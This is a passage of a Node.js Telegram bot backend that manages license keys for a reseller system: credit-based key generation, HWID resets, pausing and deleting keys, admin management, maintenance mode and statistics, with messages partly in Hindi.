            await bot.sendMessage(replyChatId, `📋 First 10 Keys:\n\n${preview}`);
            await bot.deleteMessage(replyChatId, statusMsg.message_id).catch(() => {});
            await bot.answerCallbackQuery(query.id, { text: `${count} ${selectedPanel} keys ready!` }).catch(() => {});
        } catch (e) {
            console.error('Bulk gen error:', e);
            await bot.sendMessage(replyChatId, `⚠️ Error: ${e.message}`);
            await bot.answerCallbackQuery(query.id, { text: "Bulk generation error!" }).catch(() => {});
        }
    }
    
    // Note: this callback handler covers ALL callback queries including paidv2 & bulkpanel
    bot.on('callback_query', async (query) => {
        try {
            const data = query.data || "";
            const clickerId = query.from.id;
            const replyChatId = query.message ? query.message.chat.id : clickerId;
    
            if (data.startsWith("bulkpanel:")) {
                const parts = data.split(":");
                const selectedPanel = parts[1] === 'PAID_V2' ? 'PAID_V2' : 'DEFAULT';
                const reqId = parts.slice(2).join(":");
                const pending = pendingBulkKey.get(reqId);
                if (!pending) return bot.answerCallbackQuery(query.id, { text: "Bulk request expire ho gaya." });
                if (pending.userId !== clickerId && clickerId !== MAIN_OWNER_ID) {
                    return bot.answerCallbackQuery(query.id, { text: "Sirf owner ke liye.", show_alert: true });
                }
                pendingBulkKey.delete(reqId);
                await bot.answerCallbackQuery(query.id, { text: `${selectedPanel} bulk shuru...` });
                await runBulkGeneration(query, pending, selectedPanel);
                return;
            }
    
            if (data.startsWith("paidv2:")) {
                const reqId = data.slice("paidv2:".length);
                const pending = pendingNewKey.get(reqId);
                if (!pending) return bot.answerCallbackQuery(query.id, { text: "Request expire ho gaya." });
                if (pending.userId !== clickerId && clickerId !== MAIN_OWNER_ID) {
                    return bot.answerCallbackQuery(query.id, { text: "Sirf requester ke liye.", show_alert: true });
                }
                pendingNewKey.delete(reqId);
                const days = pending.days;
                const requiredCredits = days;
                if (clickerId !== MAIN_OWNER_ID) {
                    const adminData = await AdminModel.findOne({ userId: clickerId });
                    if (!adminData || adminData.credits < requiredCredits) {
                        await bot.answerCallbackQuery(query.id, { text: "Insufficient credits!" });
                        return bot.sendMessage(replyChatId, `❌ Need ${requiredCredits} credits.`);
                    }
                    adminData.credits -= requiredCredits;
                    await adminData.save();
                }
                let newKey = ""; let saved = false;
                const expiryTime = Date.now() + (days * 24 * 60 * 60 * 1000);
                for (let attempt = 0; attempt < 5; attempt++) {
                    newKey = generateRandomM1Key();
                    try {
                        await KeyModel.create({
                            key: newKey, panel: 'PAID_V2', expiry: expiryTime,
                            createdBy: clickerId, hwid: null, isPaused: false, pausedRemainingTime: 0
                        });
                        saved = true; break;
                    } catch (err) { if (err.code !== 11000) throw err; }
                }
                if (!saved) {
                    if (clickerId !== MAIN_OWNER_ID) {
                        await AdminModel.findOneAndUpdate({ userId: clickerId }, { $inc: { credits: requiredCredits } });
                    }
                    await bot.answerCallbackQuery(query.id, { text: "Key generate nahi ho payi!" });
                    return bot.sendMessage(replyChatId, "⚠️ Unique key generate nahi ho payi.");
                }
                await bot.answerCallbackQuery(query.id, { text: "PAID_V2 key generated!" });
                let outText = `✅ PAID_V2 Key Generated!\n\nPanel: PAID_V2\nValidity: ${days} Days\n\nKey:\n${newKey}`;
                if (clickerId !== MAIN_OWNER_ID) {
                    const ua = await AdminModel.findOne({ userId: clickerId });
                    outText += `\n\nCredits Left: ${ua ? ua.credits : 0}`;
                }
                await bot.sendMessage(replyChatId, outText);
            }
        } catch (err) {
            console.error("Callback query error:", err);
            bot.answerCallbackQuery(query.id, { text: "Error aaya!" }).catch(() => {});
        }
    });
    
    bot.onText(/\/gen(?: (.+))?/, async (msg, match) => {
        const userId = msg.from.id;
        const replyChatId = msg.chat.id;
        if (!(await isAdmin(userId))) return bot.sendMessage(replyChatId, "❌ Unauthorized!");
        let inputArg = match[1] ? match[1].trim() : "";
        let customKey = "";
        let days = 30;
        if (inputArg) {
            const parts = inputArg.split(/\s+/);
            if (parts.length === 2) { customKey = parts[0].toUpperCase(); days = parseInt(parts[1]) || 30; }
            else if (!isNaN(parts[0])) { days = parseInt(parts[0]) || 30; }
            else { customKey = parts[0].toUpperCase(); }
        }
        const requiredCredits = days;
        if (userId !== MAIN_OWNER_ID) {
            try {
                const adminData = await AdminModel.findOne({ userId });
                if (!adminData || adminData.credits < requiredCredits) {
                    const cc = adminData ? adminData.credits : 0;
                    return bot.sendMessage(replyChatId, `❌ Insufficient Credits!\nNeed: ${requiredCredits}\nHave: ${cc}`);
                }
                adminData.credits -= requiredCredits;
                await adminData.save();
            } catch (e) { return bot.sendMessage(replyChatId, "⚠️ DB error."); }
        }
        if (!customKey) customKey = generateRandomM1Key();
        const expiryTime = Date.now() + (days * 24 * 60 * 60 * 1000);
        try {
            await KeyModel.create({
                key: customKey, panel: 'DEFAULT', expiry: expiryTime,
                createdBy: userId, hwid: null, isPaused: false, pausedRemainingTime: 0
            });
            let s = `✅ DEFAULT Key Generated!\n\nPanel: DEFAULT\nValidity: ${days} Days\n\nKey:\n${customKey}`;
            if (userId !== MAIN_OWNER_ID) {
                const ua = await AdminModel.findOne({ userId });
                s += `\n\nCredits Left: ${ua ? ua.credits : 0}`;
            }
            bot.sendMessage(replyChatId, s);
        } catch (e) {
            if (userId !== MAIN_OWNER_ID) {
                await AdminModel.findOneAndUpdate({ userId }, { $inc: { credits: requiredCredits } });
            }
            bot.sendMessage(replyChatId, "⚠️ Key already exists! (Credits refunded)");
        }
    });
    
    bot.onText(/\/maintenance(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const arg = match[1] ? match[1].toLowerCase().trim() : "";
        if (arg === 'on') {
            try {
                await SettingModel.findOneAndUpdate({ name: 'maintenance' }, { value: 'true' }, { upsert: true, new: true });
                bot.sendMessage(chatId, "🔒 MAINTENANCE ON");
            } catch (e) { bot.sendMessage(chatId, `⚠️ ${e.message}`); }
        } else if (arg === 'off') {
            try {
                await SettingModel.findOneAndUpdate({ name: 'maintenance' }, { value: 'false' }, { upsert: true, new: true });
                bot.sendMessage(chatId, "🔓 MAINTENANCE OFF");
            } catch (e) { bot.sendMessage(chatId, `⚠️ ${e.message}`); }
        } else if (arg === 'status') {
            const isOn = await isMaintenanceMode();
            bot.sendMessage(chatId, `🔧 Maintenance: ${isOn ? '🔒 ON' : '🔓 OFF'}`);
        } else {
            bot.sendMessage(chatId, "⚠️ Usage:\n/maintenance on\n/maintenance off\n/maintenance status");
        }
    });
    
    bot.onText(/\/mycredits/, async (msg) => {
        const chatId = msg.from.id;
        if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
        if (chatId === MAIN_OWNER_ID) return bot.sendMessage(chatId, "👑 Main Owner: Unlimited credits!");
        try {
            const adminData = await AdminModel.findOne({ userId: chatId });
            bot.sendMessage(chatId, `💰 Your Credits: ${adminData ? adminData.credits : 0}`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/addadmin(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const input = match[1] ? match[1].trim().split(/\s+/) : [];
        const newAdminId = parseInt(input[0]);
        const credits = parseInt(input[1]) || 0;
        if (!newAdminId || isNaN(newAdminId)) return bot.sendMessage(chatId, "⚠️ Usage: /addadmin 123456789 500");
        try {
            await AdminModel.create({ userId: newAdminId, credits });
            bot.sendMessage(chatId, `✅ Added ${newAdminId} with ${credits} credits!`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ User already admin or DB error."); }
    });
    
    bot.onText(/\/addcredits(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const input = match[1] ? match[1].trim().split(/\s+/) : [];
        const targetId = parseInt(input[0]);
        const addAmt = parseInt(input[1]);
        if (!targetId || isNaN(targetId) || isNaN(addAmt)) return bot.sendMessage(chatId, "⚠️ Usage: /addcredits 123456789 100");
        try {
            const adminData = await AdminModel.findOneAndUpdate({ userId: targetId }, { $inc: { credits: addAmt } }, { new: true });
            if (adminData) bot.sendMessage(chatId, `✅ Added ${addAmt} credits to ${targetId}.\n💰 New: ${adminData.credits}`);
            else bot.sendMessage(chatId, "❌ Admin not found.");
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/deladmin(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const targetId = parseInt(match[1]);
        if (!targetId || isNaN(targetId)) return bot.sendMessage(chatId, "⚠️ Usage: /deladmin 123456789");
        try {
            const deleted = await AdminModel.findOneAndDelete({ userId: targetId });
            bot.sendMessage(chatId, deleted ? `✅ Removed ${targetId}.` : "❌ Admin not found.");
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/adminlist/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const admins = await AdminModel.find({});
            let msgText = `👑 Main Owner: ${MAIN_OWNER_ID}\n\n🛡️ Admins:\n`;
            if (admins.length === 0) msgText += "No sub-admins.";
            else admins.forEach((adm, i) => { msgText += `${i + 1}. ${adm.userId} | Credits: ${adm.credits}\n`; });
            bot.sendMessage(chatId, msgText);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/reset (.+)/, async (msg, match) => {
        const chatId = msg.from.id;
        if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
        const targetKey = match[1].trim().toUpperCase();
        try {
            const updated = await KeyModel.findOneAndUpdate({ key: targetKey }, { hwid: null }, { new: true });
            bot.sendMessage(chatId, updated ? `✅ HWID Reset! ${targetKey} unlocked.` : "❌ Key not found!");
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/mykeys/, async (msg) => {
        const chatId = msg.from.id;
        if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "❌ Unauthorized!");
        try {
            const keys = await KeyModel.find({ createdBy: chatId }).sort({ expiry: -1 }).limit(20);
            if (keys.length === 0) return bot.sendMessage(chatId, "📂 No keys yet.");
            let m = "📋 YOUR KEYS (Last 20):\n\n";
            keys.forEach((k, i) => {
                const status = k.isPaused ? "⏸️" : (Date.now() > k.expiry) ? "🔴" : "🟢";
                const lock = k.hwid ? "🔒" : "🔓";
                m += `${i + 1}. ${k.key} [${k.panel || 'DEFAULT'}] | ${status} ${lock}\n`;
            });
            bot.sendMessage(chatId, m);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/pausekeys/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const currentTime = Date.now();
            const activeKeys = await KeyModel.find({ isPaused: false, expiry: { $gt: currentTime } });
            let count = 0;
            for (const k of activeKeys) {
                k.pausedRemainingTime = k.expiry - currentTime;
                k.isPaused = true;
                await k.save();
                count++;
            }
            bot.sendMessage(chatId, `⏸️ ${count} keys paused!`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/unpausekeys/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const pausedKeys = await KeyModel.find({ isPaused: true });
            const currentTime = Date.now();
            let count = 0;
            for (const k of pausedKeys) {
                k.expiry = currentTime + k.pausedRemainingTime;
                k.isPaused = false;
                k.pausedRemainingTime = 0;
                await k.save();
                count++;
            }
            bot.sendMessage(chatId, `▶️ ${count} keys resumed!`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/resellerstats/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const stats = await KeyModel.aggregate([
                { $group: { _id: "$createdBy", totalKeys: { $sum: 1 } } },
                { $sort: { totalKeys: -1 } }
            ]);
            let m = "📊 RESELLER STATS:\n\n";
            stats.forEach((st, idx) => {
                const nameLabel = (st._id === MAIN_OWNER_ID) ? "Main Owner" : `Admin ${st._id}`;
                m += `${idx + 1}. ${nameLabel} — ${st.totalKeys} keys\n`;
            });
            bot.sendMessage(chatId, m);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/resellerkeys(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const resellerId = parseInt(match[1]);
        if (!resellerId || isNaN(resellerId)) return bot.sendMessage(chatId, "⚠️ Usage: /resellerkeys 123456789");
        try {
            const keys = await KeyModel.find({ createdBy: resellerId }).sort({ expiry: -1 }).limit(25);
            if (keys.length === 0) return bot.sendMessage(chatId, "📂 No keys.");
            let m = `📋 Keys by ${resellerId}:\n\n`;
            keys.forEach((k, i) => {
                const s = k.isPaused ? "⏸️" : (Date.now() > k.expiry) ? "🔴" : "🟢";
                const l = k.hwid ? "🔒" : "🔓";
                m += `${i + 1}. ${k.key} [${k.panel || 'DEFAULT'}] (${s} ${l})\n`;
            });
            bot.sendMessage(chatId, m);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/resellerdelkeys(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const resellerId = parseInt(match[1]);
        if (!resellerId || isNaN(resellerId)) return bot.sendMessage(chatId, "⚠️ Usage: /resellerdelkeys 123456789");
        try {
            const result = await KeyModel.deleteMany({ createdBy: resellerId });
            bot.sendMessage(chatId, `✅ Deleted ${result.deletedCount} keys of ${resellerId}.`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/delallkeys/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const result = await KeyModel.deleteMany({});
            bot.sendMessage(chatId, `🗑️ Deleted ${result.deletedCount} keys!`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/deloldkeys/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const currentTime = Date.now();
            const result = await KeyModel.deleteMany({ $or: [{ expiry: { $lt: currentTime } }, { hwid: null }] });
            bot.sendMessage(chatId, `🧹 Removed ${result.deletedCount} old keys!`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/allkeys/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const keys = await KeyModel.find({}).sort({ expiry: -1 }).limit(25);
            if (keys.length === 0) return bot.sendMessage(chatId, "📂 No keys.");
            let m = "📋 ALL RECENT KEYS (Max 25):\n\n";
            keys.forEach((k, i) => {
                const s = k.isPaused ? "⏸️" : (Date.now() > k.expiry) ? "🔴" : "🟢";
                const l = k.hwid ? "🔒" : "🔓";
                m += `${i + 1}. ${k.key} [${k.panel || 'DEFAULT'}] (${s} ${l}) [${k.createdBy}]\n`;
            });
            bot.sendMessage(chatId, m);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/delkey (.+)/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const targetKey = match[1].trim().toUpperCase();
        try {
            const deleted = await KeyModel.findOneAndDelete({ key: targetKey });
            bot.sendMessage(chatId, deleted ? `✅ Deleted ${targetKey}!` : "❌ Key not found.");
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/systemstats/, async (msg) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        try {
            const totalKeys = await KeyModel.countDocuments();
            const pausedKeysCount = await KeyModel.countDocuments({ isPaused: true });
            const expiredKeys = await KeyModel.countDocuments({ expiry: { $lt: Date.now() }, isPaused: false });
            const activeKeys = totalKeys - expiredKeys - pausedKeysCount;
            const lockedKeys = await KeyModel.countDocuments({ hwid: { $ne: null } });
            const totalAdmins = await AdminModel.countDocuments();
            const maintenanceStatus = await isMaintenanceMode();
            let statsMsg = "📊 SYSTEM STATS 📊\n\n";
            statsMsg += `🔧 Maintenance: ${maintenanceStatus ? '🔒 ON' : '🔓 OFF'}\n`;
            statsMsg += `📦 Total Keys: ${totalKeys}\n`;
            statsMsg += `🟢 Active: ${activeKeys}\n`;
            statsMsg += `⏸️ Paused: ${pausedKeysCount}\n`;
            statsMsg += `🔴 Expired: ${expiredKeys}\n`;
            statsMsg += `🔒 Locked: ${lockedKeys}\n`;
            statsMsg += `👥 Admins: ${totalAdmins}\n`;
            statsMsg += `📱 Online devices: ${[...activeDevices.values()].filter(d => Date.now() - d.lastSeen < DEVICE_TIMEOUT_MS).length}\n`;
            bot.sendMessage(chatId, statsMsg);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    bot.onText(/\/broadcast(?: (.+))?/, async (msg, match) => {
        const chatId = msg.from.id;
        if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "❌ Sirf Main Owner!");
        const broadcastMsg = match[1] ? match[1].trim() : "";
        if (!broadcastMsg) return bot.sendMessage(chatId, "⚠️ Usage: /broadcast Your message");
        try {
            const admins = await AdminModel.find({});
            let count = 0;
            for (const admin of admins) {
                try {
                    await bot.sendMessage(admin.userId, `📢 ANNOUNCEMENT:\n\n${broadcastMsg}`);
                    count++;
                } catch (err) {}
            }
            bot.sendMessage(chatId, `✅ Sent to ${count} admins!`);
        } catch (e) { bot.sendMessage(chatId, "⚠️ Error."); }
    });
    
    // --- SAFETY ---
    process.on('uncaughtException', (err) => console.error('Uncaught Exception:', err));
    process.on('unhandledRejection', (reason) => console.error('Unhandled Rejection:', reason));
    
    app.listen(PORT, () => {
        console.log(`Server running on port ${PORT}`);
    });
